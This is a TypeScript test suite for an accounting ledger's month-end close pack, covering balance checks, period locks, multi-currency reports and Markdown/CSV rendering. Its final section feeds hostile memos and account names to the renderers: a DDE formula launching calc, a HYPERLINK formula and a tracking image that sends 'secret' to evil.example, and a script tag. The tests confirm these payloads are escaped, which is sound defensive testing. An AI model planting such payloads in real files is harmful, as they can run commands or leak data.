import { describe, expect, it } from "vitest";
import {
  CHECK_IDS,
  type LedgerView,
  type NewEntry,
  Ledger,
  buildClosePack,
  closePackFiles,
  renderCloseCsv,
  renderCloseMarkdown,
} from "../src/index";
import {
  chartLedger,
  expectCode,
  fakeClock,
  multiCurrencyLedger,
  sampleLedger,
  usd,
  withGhostEntry,
} from "./helpers";

/** Minimal RFC 4180 reader: enough to check that every row has the same number of cells. */
function parseCsv(text: string): string[][] {
  const rows: string[][] = [];
  let row: string[] = [];
  let cell = "";
  let quoted = false;
  for (let i = 0; i < text.length; i++) {
    const c = text[i] as string;
    if (quoted) {
      if (c === '"' && text[i + 1] === '"') {
        cell += '"';
        i++;
      } else if (c === '"') quoted = false;
      else cell += c;
    } else if (c === '"') quoted = true;
    else if (c === ",") {
      row.push(cell);
      cell = "";
    } else if (c === "\n") {
      row.push(cell);
      rows.push(row);
      row = [];
      cell = "";
    } else cell += c;
  }
  if (cell !== "" || row.length > 0) throw new Error("csv does not end with a newline");
  return rows;
}

const closed = (): Ledger => {
  const l = sampleLedger();
  l.closePeriod("2026-10", { by: "finance", note: "October reviewed" });
  return l;
};

const failedIds = (view: LedgerView, period = "2026-10"): string[] =>
  buildClosePack(view, period)
    .checks.filter((c) => !c.ok)
    .map((c) => c.id);

describe("close pack for the worked example (October 2026)", () => {
  it("passes every check once the month is closed", () => {
    const pack = buildClosePack(closed(), "2026-10");
    expect(pack).toMatchObject({
      period: "2026-10",
      from: "2026-10-01",
      to: "2026-10-31",
      state: "locked",
      ok: true,
      readyToClose: true,
      currencies: ["USD"],
    });
    expect(pack.checks.map((c) => [c.id, c.ok])).toEqual([
      ["TRIAL_BALANCE_ZERO", true],
      ["BALANCE_SHEET_EQUATION", true],
      ["NO_UNBALANCED_ENTRIES", true],
      ["LEDGER_INTEGRITY", true],
      ["ROLL_FORWARD", true],
      ["PERIOD_LOCKED", true],
    ]);
    expect(Object.values(CHECK_IDS).sort()).toEqual(pack.checks.map((c) => c.id).sort());
  });

  it("explains each check with the figures it compared", () => {
    const d = Object.fromEntries(
      buildClosePack(closed(), "2026-10").checks.map((c) => [c.id, c.detail]),
    );
    expect(d["TRIAL_BALANCE_ZERO"]).toBe("USD: debits 41270.00 = credits 41270.00");
    expect(d["BALANCE_SHEET_EQUATION"]).toBe(
      "USD: assets 33220.00 = liabilities 4270.00 + equity 28950.00",
    );
    expect(d["NO_UNBALANCED_ENTRIES"]).toBe(
      "10 entries through 2026-10-31 checked, each balanced in every currency",
    );
    expect(d["ROLL_FORWARD"]).toBe("13 accounts checked");
    expect(d["PERIOD_LOCKED"]).toBe("closed; sealed by the close record shown as the basis");
  });

  it("is ready to close but not yet closed while the month is open", () => {
    const l = sampleLedger();
    const pack = buildClosePack(l, "2026-10");
    expect(pack).toMatchObject({ state: "open", ok: false, readyToClose: true });
    expect(failedIds(l)).toEqual(["PERIOD_LOCKED"]);
    expect(pack.checks.find((c) => c.id === "PERIOD_LOCKED")?.detail).toBe(
      "open; close 2026-10 after review",
    );
    expect(pack.basis).toEqual({ kind: "head", hash: l.headHash() });
  });

  it("points a closed month at the close record that sealed it", () => {
    const l = closed();
    const [close] = l.periodEvents();
    expect(buildClosePack(l, "2026-10").basis).toEqual({ kind: "close-record", hash: close?.hash });
  });

  it("reports opening, movement and closing for every account, worked out by hand", () => {
    const rows = buildClosePack(closed(), "2026-10").activity.map((a) => [
      a.code,
      a.openingMinor,
      a.debitsMinor,
      a.creditsMinor,
      a.closingMinor,
    ]);
    expect(rows).toEqual([
      ["1000", 0n, usd(35600), usd(7180), usd(28420)], // 20000 + 3600 + 12000; 2400 + 600 + 4000 + 180
      ["1100", 0n, usd(16800), usd(12000), usd(4800)],
      ["2000", 0n, usd(600), usd(600), 0n],
      ["2100", 0n, usd(530), usd(3400), usd(2870)], // natural sign: credits less debits
      ["2200", 0n, 0n, usd(1400), usd(1400)],
      ["3000", 0n, 0n, usd(20000), usd(20000)],
      ["4100", 0n, 0n, usd(14000), usd(14000)],
      ["4200", 0n, 0n, usd(3000), usd(3000)],
      ["5100", 0n, usd(2000), 0n, usd(2000)],
      ["5200", 0n, usd(500), 0n, usd(500)],
      ["5300", 0n, usd(150), 0n, usd(150)],
      ["6000", 0n, usd(5000), 0n, usd(5000)],
      ["6100", 0n, usd(400), 0n, usd(400)],
    ]);
  });

  it("lists the month's journal by date, then posting order", () => {
    const pack = buildClosePack(closed(), "2026-10");
    expect(pack.journal.map((e) => e.id)).toEqual(
      Array.from({ length: 10 }, (_, i) => `je-${String(i + 1).padStart(3, "0")}`),
    );
    expect(pack.fxClearing).toEqual([]);
  });

  it("carries the statements of the month", () => {
    const pack = buildClosePack(closed(), "2026-10");
    expect(pack.trialBalance.totals[0]).toMatchObject({ debitMinor: usd(41270), balanced: true });
    expect(pack.incomeStatement.currencies[0]?.netIncomeMinor).toBe(usd(8950));
    expect(pack.balanceSheet.currencies[0]).toMatchObject({
      totalAssetsMinor: usd(33220),
      totalEquityMinor: usd(28950),
      differenceMinor: 0n,
    });
  });
});

describe("close pack markdown", () => {
  const md = renderCloseMarkdown(buildClosePack(closed(), "2026-10"));

  it("shows the result, the checks and the figures worked out by hand", () => {
    for (const line of [
      "# Close pack 2026-10",
      "- Period: 2026-10-01 to 2026-10-31",
      "- State: locked (closed)",
      "- Result: all checks passed",
      "- Entries in period: 10",
      "- Currencies: USD",
      "| Trial balance sums to zero in every currency | PASS | USD: debits 41270.00 = credits 41270.00 |",
      "| Period is locked | PASS | closed; sealed by the close record shown as the basis |",
      "## Trial balance as of 2026-10-31",
      "| 1000 | Bank | 28,420.00 |  |",
      "| 2100 | VAT payable |  | 2,870.00 |",
      "|  | **Total** | **41,270.00** | **41,270.00** |",
      "## Income statement 2026-10-01 to 2026-10-31",
      "|  | **Total income** | **17,000.00** |",
      "|  | **Total expenses** | **8,050.00** |",
      "|  | **Net income** | **8,950.00** |",
      "## Balance sheet as of 2026-10-31",
      "|  | **Total assets** | **33,220.00** |",
      "|  | **Total liabilities** | **4,270.00** |",
      "|  | Current earnings (not yet closed to equity) | 8,950.00 |",
      "|  | **Total equity** | **28,950.00** |",
      "|  | **Assets less liabilities and equity** | **0.00** |",
      "## Account activity",
      "| 1000 | Bank | USD | 0.00 | 35,600.00 | 7,180.00 | 28,420.00 |",
      "## Journal",
      "| 2026-10-01 | je-001 | Owner contribution | 1000 Bank | USD | 20,000.00 |  |",
    ]) {
      expect(md, line).toContain(line);
    }
    expect(md.endsWith("\n")).toBe(true);
    expect(md).toContain("Finance drafts and records; it never moves money.");
  });

  it("indents child accounts under their header with non-breaking spaces", () => {
    expect(md).toContain("| 4000 | Revenue | 17,000.00 |");
    expect(md).toContain("| 4100 |   Consulting revenue | 14,000.00 |");
  });

  it("matches the reviewed golden file", async () => {
    // The extension keeps formatters (prettier) away: the file must equal the renderer's bytes.
    await expect(md).toMatchFileSnapshot("./golden/close-2026-10.md.golden");
  });
});

describe("close pack csv", () => {
  const files = renderCloseCsv(buildClosePack(closed(), "2026-10"));

  it("has the documented header and a constant number of cells in every row", () => {
    const headers: Record<string, string> = {
      checks: "check_id,result,title,detail",
      "trial-balance": "row_type,code,account,type,currency,debit,credit",
      "income-statement": "row_type,section,code,account,level,currency,amount",
      "balance-sheet": "row_type,section,code,account,level,currency,amount",
      activity: "code,account,type,currency,opening,debits,credits,closing",
      journal:
        "entry_id,seq,date,memo,reverses,line,account_code,account,side,currency,debit,credit,line_memo",
    };
    expect(Object.keys(files).sort()).toEqual(Object.keys(headers).sort());
    for (const [name, text] of Object.entries(files)) {
      const rows = parseCsv(text);
      expect(rows[0]?.join(","), name).toBe(headers[name]);
      const width = rows[0]?.length ?? 0;
      for (const r of rows) expect(r, `${name}: ${r.join("|")}`).toHaveLength(width);
      expect(rows.length, name).toBeGreaterThan(1);
    }
  });

  it("holds plain decimals, with no thousands separators, for spreadsheets", () => {
    const l = closed();
    const seq = l.entry("je-001")?.seq;
    expect(files["trial-balance"]).toContain("total,,,,USD,41270.00,41270.00\n");
    expect(files["trial-balance"]).toContain("account,1000,Bank,asset,USD,28420.00,0.00\n");
    expect(files["income-statement"]).toContain("total,net,,Net income,,USD,8950.00\n");
    expect(files["balance-sheet"]).toContain("computed,equity,,Current earnings,,USD,8950.00\n");
    expect(files["balance-sheet"]).toContain(
      "total,check,,Assets less liabilities and equity,,USD,0.00\n",
    );
    expect(files.activity).toContain("1000,Bank,asset,USD,0.00,35600.00,7180.00,28420.00\n");
    expect(files.activity).toContain(
      "2100,VAT payable,liability,USD,0.00,530.00,3400.00,2870.00\n",
    );
    expect(files.journal).toContain(
      `je-001,${seq},2026-10-01,Owner contribution,,1,1000,Bank,debit,USD,20000.00,,\n`,
    );
    expect(files.checks).toContain(
      "TRIAL_BALANCE_ZERO,PASS,Trial balance sums to zero in every currency,",
    );
    // Every amount cell is empty or a plain decimal: no separators, no currency signs.
    const amountColumns = ["debit", "credit", "amount", "opening", "debits", "credits", "closing"];
    for (const [name, text] of Object.entries(files)) {
      const [header = [], ...rows] = parseCsv(text);
      header.forEach((h, i) => {
        if (!amountColumns.includes(h)) return;
        for (const r of rows) expect(r[i], `${name}.${h}`).toMatch(/^(-?\d+\.\d\d)?$/);
      });
    }
  });

  it("names every file after the period", () => {
    const names = Object.keys(closePackFiles(buildClosePack(closed(), "2026-10"))).sort();
    expect(names).toEqual([
      "close-2026-10-activity.csv",
      "close-2026-10-balance-sheet.csv",
      "close-2026-10-checks.csv",
      "close-2026-10-income-statement.csv",
      "close-2026-10-journal.csv",
      "close-2026-10-trial-balance.csv",
      "close-2026-10.md",
    ]);
  });

  it("matches the reviewed golden files", async () => {
    for (const [name, text] of Object.entries(files)) {
      await expect(text).toMatchFileSnapshot(`./golden/close-2026-10-${name}.csv`);
    }
  });
});

describe("close pack is deterministic", () => {
  it("renders the same bytes every time from the same books", () => {
    const l = closed();
    const a = closePackFiles(buildClosePack(l, "2026-10"));
    const b = closePackFiles(buildClosePack(l, "2026-10"));
    expect(b).toEqual(a);
    expect(buildClosePack(l, "2026-10")).toEqual(buildClosePack(l, "2026-10"));
  });

  it("renders the same bytes from books rebuilt from their snapshot", () => {
    const l = closed();
    const back = Ledger.fromSnapshot(l.exportSnapshot());
    expect(closePackFiles(buildClosePack(back, "2026-10"))).toEqual(
      closePackFiles(buildClosePack(l, "2026-10")),
    );
  });

  it("contains no timestamps and does not depend on the clock", () => {
    const books = (start: string): Ledger => {
      const l = new Ledger({ clock: fakeClock(start) });
      for (const e of closed().entries()) {
        if (!l.account("bank")) for (const a of closed().accounts()) l.addAccount(a);
        l.postJson({
          id: e.id,
          date: e.date,
          memo: e.memo,
          lines: e.lines.map((x) => ({
            account: x.account,
            side: x.side,
            amountMinor: x.amountMinor.toString(),
          })),
          ...(e.meta && Object.keys(e.meta).length ? { meta: e.meta } : {}),
        });
      }
      l.closePeriod("2026-10", { by: "finance", note: "October reviewed" });
      return l;
    };
    const early = closePackFiles(buildClosePack(books("2026-11-01T08:00:00.000Z"), "2026-10"));
    const late = closePackFiles(buildClosePack(books("2031-03-09T17:45:00.000Z"), "2026-10"));
    // The posting times differ, so the log hashes differ; only the "Basis" line may differ.
    const strip = (s: string): string => s.replace(/^- Basis: .*$/m, "- Basis: <hash>");
    for (const name of Object.keys(early)) {
      expect(strip(late[name] as string), name).toBe(strip(early[name] as string));
      expect(late[name], name).not.toMatch(/\d{4}-\d{2}-\d{2}T\d{2}:\d{2}/);
    }
    expect(early["close-2026-10.md"]).not.toBe(late["close-2026-10.md"]);
  });

  it("does not change when later months are posted and closed", () => {
    const l = closed();
    const before = closePackFiles(buildClosePack(l, "2026-10"));
    l.postJson({
      id: "nov-1",
      date: "2026-11-05",
      memo: "Pay October VAT",
      lines: [
        { account: "vat", side: "debit", amount: "2870.00" },
        { account: "bank", side: "credit", amount: "2870.00" },
      ],
    });
    l.closePeriod("2026-11");
    expect(closePackFiles(buildClosePack(l, "2026-10"))).toEqual(before);
  });

  it("does not change when a new account or currency is added after the month closed", () => {
    const l = closed();
    const before = closePackFiles(buildClosePack(l, "2026-10"));
    l.addAccount({
      id: "bank-eur",
      code: "1010",
      name: "Bank EUR",
      type: "asset",
      currency: "EUR",
    });
    l.addAccount({
      id: "newcomer",
      code: "5900",
      name: "Newcomer",
      type: "expense",
      currency: "USD",
    });
    expect(closePackFiles(buildClosePack(l, "2026-10"))).toEqual(before);
  });

  it("changes when an open month changes, and says so in its basis", () => {
    const l = sampleLedger();
    const a = buildClosePack(l, "2026-10");
    l.postJson({
      id: "late",
      date: "2026-10-31",
      memo: "One more",
      lines: [
        { account: "software", side: "debit", amount: "10.00" },
        { account: "bank", side: "credit", amount: "10.00" },
      ],
    });
    const b = buildClosePack(l, "2026-10");
    expect(renderCloseMarkdown(b)).not.toBe(renderCloseMarkdown(a));
    expect(b.basis.hash).not.toBe(a.basis.hash);
    expect(b.incomeStatement.currencies[0]?.netIncomeMinor).toBe(usd(8940));
  });
});

describe("close pack and the period lock", () => {
  it("a closed month refuses back-dated postings and its pack does not move", () => {
    const l = closed();
    const before = closePackFiles(buildClosePack(l, "2026-10"));
    const entry: NewEntry = {
      id: "backdated",
      date: "2026-10-31",
      memo: "Slipped in after close",
      lines: [
        { account: "software", side: "debit", amountMinor: usd(10) },
        { account: "bank", side: "credit", amountMinor: usd(10) },
      ],
    };
    expectCode(() => l.post(entry), "PERIOD_LOCKED");
    expectCode(() => l.post({ ...entry, date: "2026-10-01" }), "PERIOD_LOCKED");
    expectCode(() => l.post({ ...entry, date: "2026-09-30" }), "PERIOD_LOCKED");
    expectCode(() => l.reverse("je-003", "2026-10-31"), "PERIOD_LOCKED");
    expect(closePackFiles(buildClosePack(l, "2026-10"))).toEqual(before);
    // The correction goes into the next open month, as a reversal.
    l.reverse("je-003", "2026-11-02");
    expect(closePackFiles(buildClosePack(l, "2026-10"))).toEqual(before);
    expect(buildClosePack(l, "2026-11").journal.map((e) => e.id)).toEqual(["rev:je-003"]);
  });

  it("a reopened month is open again, and closing it again seals a new basis", () => {
    const l = closed();
    const first = buildClosePack(l, "2026-10");
    l.reopen("2026-10", { reason: "missed a receipt", by: "finance" });
    const open = buildClosePack(l, "2026-10");
    expect(open).toMatchObject({ state: "open", ok: false, readyToClose: true });
    expect(open.basis.kind).toBe("head");
    l.closePeriod("2026-10");
    const again = buildClosePack(l, "2026-10");
    expect(again).toMatchObject({ state: "locked", ok: true });
    expect(again.basis.kind).toBe("close-record");
    expect(again.basis.hash).not.toBe(first.basis.hash);
  });

  it("says which earlier months still have to be closed", () => {
    const l = chartLedger();
    const e = (id: string, date: string): NewEntry => ({
      id,
      date,
      memo: id,
      lines: [
        { account: "bank", side: "debit", amountMinor: 100n },
        { account: "capital", side: "credit", amountMinor: 100n },
      ],
    });
    l.post(e("sep", "2026-09-10"));
    l.post(e("oct", "2026-10-10"));
    const pack = buildClosePack(l, "2026-10");
    expect(pack.checks.find((c) => c.id === "PERIOD_LOCKED")?.detail).toBe(
      "open; earlier months with entries are not closed yet: 2026-09",
    );
    // The ledger itself refuses to close October first.
    expectCode(() => l.closePeriod("2026-10"), "PERIOD_ORDER");
    l.closePeriod("2026-09");
    l.closePeriod("2026-10");
    expect(buildClosePack(l, "2026-10").ok).toBe(true);
    expect(buildClosePack(l, "2026-09").ok).toBe(true);
  });

  it("a month skipped by a later close is covered by that close record", () => {
    const l = chartLedger();
    l.post({
      id: "sep",
      date: "2026-09-10",
      memo: "september",
      lines: [
        { account: "bank", side: "debit", amountMinor: 100n },
        { account: "capital", side: "credit", amountMinor: 100n },
      ],
    });
    l.closePeriod("2026-09");
    // October has no entries, so closing November locks October with it.
    l.closePeriod("2026-11");
    const [, november] = l.periodEvents();
    const pack = buildClosePack(l, "2026-10");
    expect(pack.state).toBe("locked");
    expect(pack.basis).toEqual({ kind: "close-record", hash: november?.hash });
    expect(pack.ok).toBe(true);
  });
});

describe("close pack checks fail when the books are wrong", () => {
  it("flags an unbalanced entry in the trial balance, the equation and the entry check", () => {
    const l = closed();
    const view = withGhostEntry(l);
    expect(failedIds(view)).toEqual([
      "TRIAL_BALANCE_ZERO",
      "BALANCE_SHEET_EQUATION",
      "NO_UNBALANCED_ENTRIES",
    ]);
    const pack = buildClosePack(view, "2026-10");
    expect(pack).toMatchObject({ ok: false, readyToClose: false });
    expect(pack.checks.find((c) => c.id === "NO_UNBALANCED_ENTRIES")?.detail).toBe(
      "unbalanced: ghost",
    );
    expect(pack.checks.find((c) => c.id === "TRIAL_BALANCE_ZERO")?.detail).toBe(
      "USD: debits 41271.00 != credits 41270.99",
    );
    const text = renderCloseMarkdown(pack);
    expect(text).toContain("- Result: 3 checks failed");
    expect(text).toContain("| Trial balance sums to zero in every currency | FAIL |");
    expect(text).toContain("| No unbalanced entries | FAIL | unbalanced: ghost |");
    expect(renderCloseCsv(pack).checks).toContain(
      "NO_UNBALANCED_ENTRIES,FAIL,No unbalanced entries,unbalanced: ghost\n",
    );
  });

  it("flags a broken hash chain", () => {
    const l = closed();
    const view: LedgerView = {
      accounts: () => l.accounts(),
      entries: () => l.entries(),
      currencyScale: (c) => l.currencyScale(c),
      lockedThrough: () => l.lockedThrough(),
      isLocked: (d) => l.isLocked(d),
      periodEvents: () => l.periodEvents(),
      headHash: () => l.headHash(),
      verify: () => ({
        ok: false,
        recordCount: 27,
        headHash: l.headHash(),
        problems: ["record 12: record hash mismatch"],
      }),
    };
    expect(failedIds(view)).toEqual(["LEDGER_INTEGRITY"]);
    expect(
      buildClosePack(view, "2026-10").checks.find((c) => c.id === "LEDGER_INTEGRITY")?.detail,
    ).toBe("record 12: record hash mismatch");
  });

  it("does not count entries after the period against the period", () => {
    const l = closed();
    l.postJson({
      id: "nov-1",
      date: "2026-11-05",
      memo: "later",
      lines: [
        { account: "vat", side: "debit", amount: "1.00" },
        { account: "bank", side: "credit", amount: "1.00" },
      ],
    });
    // A bad entry dated in November is November's problem, not October's.
    const view = withGhostEntry(l);
    const entries = view.entries;
    const ghostInNovember: LedgerView = {
      ...view,
      entries: () => entries().map((e) => (e.id === "ghost" ? { ...e, date: "2026-11-30" } : e)),
    };
    expect(failedIds(ghostInNovember, "2026-10")).toEqual([]);
    expect(failedIds(ghostInNovember, "2026-11")).toContain("NO_UNBALANCED_ENTRIES");
  });
});

describe("close pack with several currencies", () => {
  it("has a section per currency and shows the clearing positions", () => {
    const l = multiCurrencyLedger();
    l.closePeriod("2026-05");
    const pack = buildClosePack(l, "2026-05");
    expect(pack).toMatchObject({
      ok: true,
      currencies: ["EUR", "USD"],
      scales: { EUR: 2, USD: 2 },
    });
    expect(pack.fxClearing.map((f) => [f.currency, f.code, f.balanceMinor])).toEqual([
      // equity accounts: a credit balance is positive, so the USD debit leg shows as negative
      ["USD", "1900", -usd(1000)],
      ["EUR", "1910", usd(920)],
    ]);
    const text = renderCloseMarkdown(pack);
    for (const h of ["### EUR", "### USD", "## Foreign exchange clearing"])
      expect(text).toContain(h);
    expect(text).toContain("| 1900 | fx-usd | USD | -1,000.00 |");
    expect(text).toContain("| 1910 | fx-eur | EUR | 920.00 |");
    expect(pack.checks.find((c) => c.id === "TRIAL_BALANCE_ZERO")?.detail).toBe(
      "EUR: debits 51120.00 = credits 51120.00; USD: debits 100000.00 = credits 100000.00",
    );
    expect(pack.checks.find((c) => c.id === "BALANCE_SHEET_EQUATION")?.detail).toBe(
      "EUR: assets 51120.00 = liabilities 0.00 + equity 51120.00; USD: assets 98950.00 = liabilities 0.00 + equity 98950.00",
    );
  });

  it("only lists a currency in a month where it has activity", () => {
    const l = multiCurrencyLedger();
    l.closePeriod("2026-05");
    // June has no entries at all; the carried balances still show, in both currencies.
    const june = buildClosePack(l, "2026-06");
    expect(june.journal).toEqual([]);
    expect(june.currencies).toEqual(["EUR", "USD"]);
    // April is before any entry: no currencies, an empty but valid pack.
    const april = buildClosePack(l, "2026-04");
    expect(april.currencies).toEqual([]);
    expect(april.activity).toEqual([]);
    expect(renderCloseMarkdown(april)).toContain("No entries in this period.");
  });
});

describe("close pack in later months", () => {
  it("opens November with October's closing balances", () => {
    const l = closed();
    l.postJson({
      id: "nov-1",
      date: "2026-11-05",
      memo: "Pay October VAT",
      lines: [
        { account: "vat", side: "debit", amount: "2870.00" },
        { account: "bank", side: "credit", amount: "2870.00" },
      ],
    });
    l.closePeriod("2026-11");
    const oct = buildClosePack(l, "2026-10");
    const nov = buildClosePack(l, "2026-11");
    const closing = new Map(oct.activity.map((a) => [a.accountId, a.closingMinor]));
    for (const a of nov.activity)
      expect(a.openingMinor, a.code).toBe(closing.get(a.accountId) ?? 0n);
    expect(
      nov.activity.map((a) => [
        a.code,
        a.openingMinor,
        a.debitsMinor,
        a.creditsMinor,
        a.closingMinor,
      ]),
    ).toContainEqual(["1000", usd(28420), 0n, usd(2870), usd(25550)]);
    // November's balance sheet: bank 25550 + receivables 4800 = payroll taxes 1400 + capital 20000 + earnings 8950.
    expect(nov.balanceSheet.currencies[0]).toMatchObject({
      totalAssetsMinor: usd(30350),
      totalLiabilitiesMinor: usd(1400),
      totalEquityMinor: usd(28950),
      balanced: true,
    });
    expect(nov.incomeStatement.currencies[0]).toMatchObject({ netIncomeMinor: 0n });
    expect(nov.ok).toBe(true);
  });
});

describe("close pack output is safe to open", () => {
  const hostile = (): Ledger => {
    const l = new Ledger({ clock: fakeClock() });
    l.addAccount({
      id: "bank",
      code: "1000",
      name: "Bank [click](http://evil.example)",
      type: "asset",
      currency: "USD",
    });
    l.addAccount({
      id: "sales",
      code: "4000",
      name: "=cmd|' /C calc'!A0",
      type: "income",
      currency: "USD",
    });
    const memos = [
      "![tracker](http://evil.example/p.png?d=secret)",
      "<script>alert(1)</script> & <b>bold</b>",
      "a | b | c",
      '=HYPERLINK("http://evil.example","pay here")',
      "+1+1",
      "-2+3",
      "@SUM(A1:A9)",
      "# Heading",
      "`code` and *stars* and _under_ and ~strike~",
    ];
    memos.forEach((memo, i) =>
      l.post({
        id: `h${i}`,
        date: "2026-10-05",
        memo,
        lines: [
          { account: "bank", side: "debit", amountMinor: 100n },
          { account: "sales", side: "credit", amountMinor: 100n, memo },
        ],
      }),
    );
    l.closePeriod("2026-10");
    return l;
  };

  it("escapes Markdown so a memo cannot make a link, an image, HTML or a heading", () => {
    const text = renderCloseMarkdown(buildClosePack(hostile(), "2026-10"));
    expect(text).not.toMatch(/(^|[^\\])!\[/m);
    expect(text).not.toMatch(/(^|[^\\])\]\(/m);
    // No angle bracket survives unescaped, so no tag can reach a renderer.
    expect(text).not.toMatch(/(^|[^\\])[<>]/m);
    expect(text).not.toMatch(/^#+ Heading/m);
    expect(text).toContain("\\!\\[tracker\\]");
    expect(text).toContain("\\<script\\>alert(1)\\</script\\> \\& \\<b\\>bold\\</b\\>");
    expect(text).toContain("a \\| b \\| c");
    // Table rows keep their shape: every journal row has the same number of unescaped pipes.
    const rows = text.split("\n").filter((l) => /^\| \d{4}-\d{2}-\d{2} \|/.test(l));
    expect(rows.length).toBeGreaterThan(0);
    const cells = (l: string): number => l.replace(/\\\|/g, "").split("|").length;
    for (const r of rows) expect(cells(r)).toBe(cells(rows[0] as string));
  });

  it("neutralises spreadsheet formulas in every text column of every csv", () => {
    const files = renderCloseCsv(buildClosePack(hostile(), "2026-10"));
    const textColumns: Record<string, string[]> = {
      journal: ["memo", "account", "line_memo"],
      activity: ["account"],
      "trial-balance": ["account"],
      "income-statement": ["account"],
      "balance-sheet": ["account"],
      checks: ["title", "detail"],
    };
    for (const [name, columns] of Object.entries(textColumns)) {
      const [header, ...rows] = parseCsv(files[name as keyof typeof files]);
      for (const col of columns) {
        const i = header?.indexOf(col) ?? -1;
        expect(i, `${name}.${col}`).toBeGreaterThanOrEqual(0);
        for (const r of rows) expect(r[i], `${name}.${col}: ${r[i]}`).not.toMatch(/^[=+\-@]/);
      }
    }
    // The text is kept, with a quote in front, rather than dropped.
    const journal = files.journal;
    expect(journal).toContain("'+1+1");
    expect(journal).toContain("'-2+3");
    expect(journal).toContain("'@SUM(A1:A9)");
    expect(journal).toContain("'=HYPERLINK");
  });
});

describe("close pack input and edge cases", () => {
  it("rejects anything that is not a month", () => {
    const l = sampleLedger();
    for (const p of ["2026", "2026-13", "2026-1", "2026-10-01", "October", "", "0000-01"]) {
      expectCode(() => buildClosePack(l, p), "INVALID_INPUT");
    }
  });

  it("builds an empty pack for an empty ledger", () => {
    const pack = buildClosePack(new Ledger({ clock: fakeClock() }), "2026-10");
    expect(pack).toMatchObject({
      currencies: [],
      journal: [],
      activity: [],
      readyToClose: true,
      ok: false,
    });
    expect(pack.checks.find((c) => c.id === "TRIAL_BALANCE_ZERO")?.detail).toBe("no accounts");
    const text = renderCloseMarkdown(pack);
    expect(text).toContain("- Currencies: none");
    expect(text).toContain("No activity.");
    expect(text).toContain("No entries in this period.");
  });

  it("does not change the ledger it reads", () => {
    const l = closed();
    const head = l.headHash();
    const text = l.exportSnapshot();
    closePackFiles(buildClosePack(l, "2026-10"));
    closePackFiles(buildClosePack(l, "2026-11"));
    expect(l.headHash()).toBe(head);
    expect(l.exportSnapshot()).toBe(text);
  });
});
